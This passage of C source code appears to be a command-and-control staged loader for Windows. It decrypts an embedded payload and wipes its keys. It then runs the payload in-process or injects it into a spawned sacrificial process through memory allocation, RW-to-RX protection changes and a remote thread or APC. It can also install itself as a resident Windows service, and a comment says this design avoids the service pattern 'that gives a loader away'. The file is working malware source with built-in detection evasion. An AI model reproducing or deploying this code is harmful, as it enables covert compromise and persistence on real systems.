  if (pico_kind > 0 && pico_container_has_imports(payload, payload_len)) {
    return ERROR_BAD_FORMAT;
  }
#endif
  err = spawn_sacrificial(&pi);
  if (err != NO_ERROR) {
    return err;
  }
#if defined(_WIN64)
  if (pico_kind > 0) {
    return do_inject_pico_ct(&pi, payload, payload_len, &pico);
  }
#endif

  if (!inj_alloc_rw(pi.hProcess, payload_len, &base)) {
    err = GetLastError();
    LOG(L"region allocation failed: %lu", err);
    return inject_fail(&pi, base, err);
  }
#if INJECT_DEBUG_CHILD
  g_inject_base = base;
  g_inject_size = payload_len;
#endif
  if (!inj_write(pi.hProcess, base, payload, payload_len)) {
    err = GetLastError();
    LOG(L"payload write failed: %lu", err);
    return inject_fail(&pi, base, err);
  }
  if (!inj_protect_rx(pi.hProcess, base, payload_len)) {
    err = GetLastError();
    LOG(L"protect RX failed: %lu", err);
    return inject_fail(&pi, base, err);
  }

  remote = inj_create_thread(pi.hProcess, base);
  if (remote == NULL) {
    err = GetLastError();
    LOG(L"remote thread creation failed: %lu", err);
    return inject_fail(&pi, base, err);
  }
  CloseHandle(remote);

  if (ResumeThread(pi.hThread) == (DWORD)-1) {
    err = GetLastError();
    LOG(L"ResumeThread failed: %lu", err);
    return inject_fail(&pi, base, err);
  }
  CloseHandle(pi.hThread);
  pi.hThread = NULL;

  return verify_child(&pi);
}
#endif

/* do_inject runs the build-time selected remote-injection flavor. */
static DWORD do_inject(const unsigned char *payload, size_t payload_len) {
#ifdef CLASSIC_INJECT
  return do_inject_ct(payload, payload_len);
#else
  return do_inject_apc(payload, payload_len);
#endif
}
#endif /* !SELF_LOAD */

/* self_load runs the blob in the loader process. Selected with
 * --inject self; the caller owns the thread for the life of the payload. */
#ifdef SELF_LOAD
static int self_load(const unsigned char *payload, size_t payload_len) {
  void *base;
  DWORD old = 0;

  base = c2_win_alloc(NULL, payload_len, PAGE_READWRITE);
  if (base == NULL) {
    LOG(L"self-load: VirtualAlloc failed: %lu", GetLastError());
    return -1;
  }
  memcpy(base, payload, payload_len);
  if (!VirtualProtect(base, payload_len, PAGE_EXECUTE_READ, &old)) {
    LOG(L"self-load: VirtualProtect failed: %lu", GetLastError());
    c2_win_free(base);
    return -1;
  }
  FlushInstructionCache(GetCurrentProcess(), base, payload_len);

  LOG(L"self-load: entering PICO at %p", base);
  ((void(WINAPI *)(void *))base)(NULL);
  c2_win_free(base);
  return 0;
}
#endif /* SELF_LOAD */

/* run_once performs a single foreground run of the embedded blob. */
static int run_once(void) {
  unsigned char *payload = NULL;
  size_t payload_len = 0;
#ifdef SELF_LOAD
  int self_err;
#else
  DWORD err;
#endif

  if (decrypt_payload(&payload, &payload_len) != 0) {
    wipe_embedded_secrets();
    return 1;
  }
  wipe_embedded_secrets();
#ifdef SELF_LOAD
  self_err = self_load(payload, payload_len);
  free_payload(payload, payload_len);
  return self_err == 0 ? 0 : 1;
#else
  err = do_inject(payload, payload_len);
  free_payload(payload, payload_len);
  if (err != NO_ERROR) {
    LOG(L"injection failed (error %lu)", err);
    return 1;
  }
  return 0;
#endif
}

/* --------------------------------------------------------------- service */

#ifndef STAGED_LOADER_NO_SERVICE

static void report_status(DWORD state, DWORD exit_code, DWORD checkpoint,
                          DWORD wait_hint) {
  SERVICE_STATUS ss;

  if (g_svc_handle == NULL) {
    return;
  }
  memset(&ss, 0, sizeof(ss));
  ss.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
  ss.dwCurrentState = state;
  ss.dwControlsAccepted = (state == SERVICE_RUNNING)
                              ? (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN)
                              : 0;
  ss.dwWin32ExitCode = exit_code;
  ss.dwCheckPoint = checkpoint;
  ss.dwWaitHint = wait_hint;
  SetServiceStatus(g_svc_handle, &ss);
}

static DWORD WINAPI ctrl_handler(DWORD ctrl, DWORD evt_type, void *evt_data,
                                 void *ctx) {
  (void)evt_type;
  (void)evt_data;
  (void)ctx;

  switch (ctrl) {
  case SERVICE_CONTROL_STOP:
  case SERVICE_CONTROL_SHUTDOWN:
    report_status(SERVICE_STOP_PENDING, NO_ERROR, 1, 30000);
    /* Kill the sacrificial process and let do_inject's poll loop notice the
     * stop event / dead child and perform its own handle cleanup. We never
     * close the shared handle here (do_inject owns it) to avoid a
     * double-close race; a redundant TerminateProcess is harmless. */
#ifndef SELF_LOAD
    if (g_child != NULL) {
      TerminateProcess(g_child, 1);
    }
#endif
    SetEvent(g_stop_event);
    return NO_ERROR;
  case SERVICE_CONTROL_INTERROGATE:
    return NO_ERROR;
  default:
    return ERROR_CALL_NOT_IMPLEMENTED;
  }
}

static VOID WINAPI service_main(DWORD argc, LPWSTR *argv) {
  unsigned char *payload = NULL;
  size_t payload_len = 0;
  DWORD err;

  (void)argc;
  (void)argv;

  g_stop_event = CreateEventW(NULL, TRUE, FALSE, NULL);
  g_svc_handle =
      RegisterServiceCtrlHandlerExW(g_service_name, ctrl_handler, NULL);
  if (g_svc_handle == NULL) {
    LOG(L"RegisterServiceCtrlHandlerExW failed: %lu", GetLastError());
    return;
  }

  report_status(SERVICE_START_PENDING, NO_ERROR, 1, 10000);

  if (decrypt_payload(&payload, &payload_len) != 0) {
    wipe_embedded_secrets();
    err = ERROR_RESOURCE_DATA_NOT_FOUND;
  } else {
    wipe_embedded_secrets();
    report_status(SERVICE_RUNNING, NO_ERROR, 0, 0);
#ifdef SELF_LOAD
    err = self_load(payload, payload_len) == 0 ? NO_ERROR : ERROR_GEN_FAILURE;
    free_payload(payload, payload_len);
#else
    err = do_inject(payload, payload_len);
    free_payload(payload, payload_len);
    /* Normal service lifecycle: after a successful injection stay resident
     * and wait for the SCM to stop us. The agent already runs in the
     * sacrificial process, so idling here costs nothing and avoids the
     * one-shot START_PENDING -> RUNNING -> STOPPED pattern that gives a
     * loader away. A stop that arrives during injection is reported as a
     * clean stop by verify_child (ERROR_CANCELLED). */
    if (err == ERROR_CANCELLED) {
      err = NO_ERROR;
    } else if (err == NO_ERROR && g_stop_event != NULL) {
      WaitForSingleObject(g_stop_event, INFINITE);
    }
#endif
  }

  report_status(SERVICE_STOPPED, err, 0, 0);
  if (g_stop_event != NULL) {
    CloseHandle(g_stop_event);
    g_stop_event = NULL;
  }
}

/* ------------------------------------------------------------- install CLI */

/* close_service_handles releases either handle if it was opened; keeps the
 * early-return paths below free of duplicated cleanup. */
static void close_service_handles(SC_HANDLE scm, SC_HANDLE svc) {
  if (svc != NULL) {
    CloseServiceHandle(svc);
  }
  if (scm != NULL) {
    CloseServiceHandle(scm);
  }
}

static int service_install(void) {
  SC_HANDLE scm;
  SC_HANDLE svc;
  wchar_t image[MAX_PATH];

  if (GetModuleFileNameW(NULL, image, MAX_PATH) == 0) {
    LOG(L"GetModuleFileNameW failed: %lu", GetLastError());
    return 1;
  }

  scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
  if (scm == NULL) {
    LOG(L"OpenSCManagerW failed (need admin?): %lu", GetLastError());
    return 1;
  }
  svc =
      CreateServiceW(scm, g_service_name, g_service_name, SERVICE_ALL_ACCESS,
                     SERVICE_WIN32_OWN_PROCESS, SERVICE_DEMAND_START,
                     SERVICE_ERROR_NORMAL, image, NULL, NULL, NULL, NULL, NULL);
  if (svc == NULL) {
    LOG(L"CreateServiceW failed: %lu", GetLastError());
    close_service_handles(scm, svc);
    return 1;
  }
  LOG(L"service '%s' installed (%s)", g_service_name, image);
#ifdef DEBUG
  wprint(L"start it with: sc start %s\n", g_service_name);
#endif
  close_service_handles(scm, svc);
  return 0;
}

static int service_uninstall(void) {
  SC_HANDLE scm;
  SC_HANDLE svc;
  SERVICE_STATUS ss;
  int i;

  scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
  if (scm == NULL) {
    LOG(L"OpenSCManagerW failed (need admin?): %lu", GetLastError());
    return 1;
  }
  svc = OpenServiceW(scm, g_service_name, SERVICE_ALL_ACCESS);
  if (svc == NULL) {
    LOG(L"OpenServiceW failed: %lu", GetLastError());
    close_service_handles(scm, svc);
    return 1;
  }
  if (ControlService(svc, SERVICE_CONTROL_STOP, &ss)) {
    LOG(L"service stopped");
    /* Wait (up to 10 s) for the service to actually stop before deleting it;
     * DeleteService fails while the service is still running. */
    for (i = 0; i < 100; i++) {
      if (!QueryServiceStatus(svc, &ss)) {
        break;
      }
      if (ss.dwCurrentState == SERVICE_STOPPED) {
        break;
      }
      Sleep(100);
    }
  }
  if (!DeleteService(svc)) {
    LOG(L"DeleteService failed: %lu", GetLastError());
    close_service_handles(scm, svc);
    return 1;
  }
  LOG(L"service '%s' removed", g_service_name);
  close_service_handles(scm, svc);
  return 0;
}

static int service_start_stop(int start) {
  SC_HANDLE scm;
  SC_HANDLE svc;
  SERVICE_STATUS ss;

  scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
  if (scm == NULL) {
    LOG(L"OpenSCManagerW failed: %lu", GetLastError());
    return 1;
  }
  svc = OpenServiceW(scm, g_service_name, SERVICE_START | SERVICE_STOP);
  if (svc == NULL) {
    LOG(L"OpenServiceW failed: %lu", GetLastError());
    close_service_handles(scm, svc);
    return 1;
  }
  if (start) {
    if (!StartServiceW(svc, 0, NULL)) {
      LOG(L"StartServiceW failed: %lu", GetLastError());
      close_service_handles(scm, svc);
      return 1;
    }
    LOG(L"service '%s' started", g_service_name);
  } else {
    if (!ControlService(svc, SERVICE_CONTROL_STOP, &ss)) {
      LOG(L"ControlService failed: %lu", GetLastError());
      close_service_handles(scm, svc);
      return 1;
    }
    LOG(L"service '%s' stop requested", g_service_name);
  }
  close_service_handles(scm, svc);
  return 0;
}

#endif /* STAGED_LOADER_NO_SERVICE */

static void print_usage(void) {
#ifdef DEBUG
#ifndef STAGED_LOADER_NO_SERVICE
  /* Long-form help for debug/lab builds only. */
  wprint(L"usage (service: %s)\n"
         L"\n"
         L"When started by the Service Control Manager this service runs the\n"
         L"embedded payload in %s and then stays resident until stopped.\n"
         L"\n"
         L"Console commands:\n"
         L"  --install      register '%s' (LocalSystem, demand start)\n"
         L"  --uninstall    remove '%s'\n"
         L"  --start        start '%s'\n"
         L"  --stop         stop '%s'\n"
         L"  --run          run once in the foreground (debugging)\n"
         L"  --help         this help\n",
         g_service_name, SACRIFICIAL_PROCESS, g_service_name, g_service_name,
         g_service_name, g_service_name);
#else
  wprint(L"usage: %s [--run]\n", g_service_name);
#endif
#else
  (void)0;
#endif
}

/* ------------------------------------------------------------------- main */

static int derive_service_name(void) {
  wchar_t *p;
  wchar_t *base;

  /* Console mode (--install/--run) addresses the service by the module
   * basename. When the SCM launches us as an own-process service the
   * dispatch-table name is ignored, so this placeholder is fine there too. */
  if (GetModuleFileNameW(NULL, g_service_name, MAX_PATH) == 0) {
    return -1;
  }
  base = g_service_name;
  for (p = g_service_name; *p != L'\0'; p++) {
    if (*p == L'\\' || *p == L'/') {
      base = p + 1;
    }
  }
  /* strip trailing ".exe" for a clean service name */
  if ((p = (wchar_t *)wl_wcsstr(base, L".exe")) != NULL && p[4] == L'\0') {
    *p = L'\0';
  }
  /* the dispatcher/SCM talk in basename terms */
  if (base != g_service_name) {
    memmove(g_service_name, base, (wl_wcslen(base) + 1) * sizeof(wchar_t));
  }
  return 0;
}

/*
 * Run is the stager's entry into the reflectively-mapped loader. The stager
 * owns argv and the blob/key buffers; they stay valid for the whole call.
 * argc counts the wide argv entries (argv[0] is the stager path).
 */
__declspec(dllexport) int __cdecl
Run(int argc, wchar_t **argv, const unsigned char *enc_payload,
    size_t enc_payload_len, const unsigned char *key, size_t key_len) {
  int i;

  if (c2_win_api_init() != 0 || wl_winapi_init() != 0) {
    return 1;
  }
  if (argc < 0 || (argc > 0 && argv == NULL) ||
      (enc_payload == NULL && enc_payload_len != 0) ||
      (key == NULL && key_len != 0)) {
    return 1;
  }

  g_enc_payload = enc_payload;
  g_enc_payload_len = enc_payload_len;
  g_key = key;
  g_key_len = key_len;

  if (derive_service_name() != 0) {
    return 1;
  }

#ifndef STAGED_LOADER_NO_SERVICE
  {
    SERVICE_TABLE_ENTRYW table[2];

    /* If the SCM launched us, this blocks until the service stops. */
    memset(table, 0, sizeof(table));
    table[0].lpServiceName = g_service_name;
    table[0].lpServiceProc = service_main;
    if (StartServiceCtrlDispatcherW(table)) {
      return 0;
    }
    if (GetLastError() != ERROR_FAILED_SERVICE_CONTROLLER_CONNECT) {
      LOG(L"StartServiceCtrlDispatcherW failed: %lu", GetLastError());
      return 1;
    }
  }
#endif

  /* Console mode. */
  for (i = 1; i < argc; i++) {
#ifndef STAGED_LOADER_NO_SERVICE
    if (wl_wcscmp(argv[i], L"--install") == 0) {
      return service_install();
    }
    if (wl_wcscmp(argv[i], L"--uninstall") == 0) {
      return service_uninstall();
    }
    if (wl_wcscmp(argv[i], L"--start") == 0) {
      return service_start_stop(1);
    }
    if (wl_wcscmp(argv[i], L"--stop") == 0) {
      return service_start_stop(0);
    }
#endif
    if (wl_wcscmp(argv[i], L"--run") == 0) {
      return run_once();
    }
    if (wl_wcscmp(argv[i], L"--help") == 0 || wl_wcscmp(argv[i], L"-h") == 0 ||
        wl_wcscmp(argv[i], L"help") == 0) {
      print_usage();
      return 0;
    }
  }
#ifndef STAGED_LOADER_NO_SERVICE
  print_usage();
  return 0;
#else
  /* Non-service host: a bare invocation performs one injection. Unrecognised
   * flags do nothing. */
  if (argc <= 1) {
    return run_once();
  }
  return 0;
#endif
}
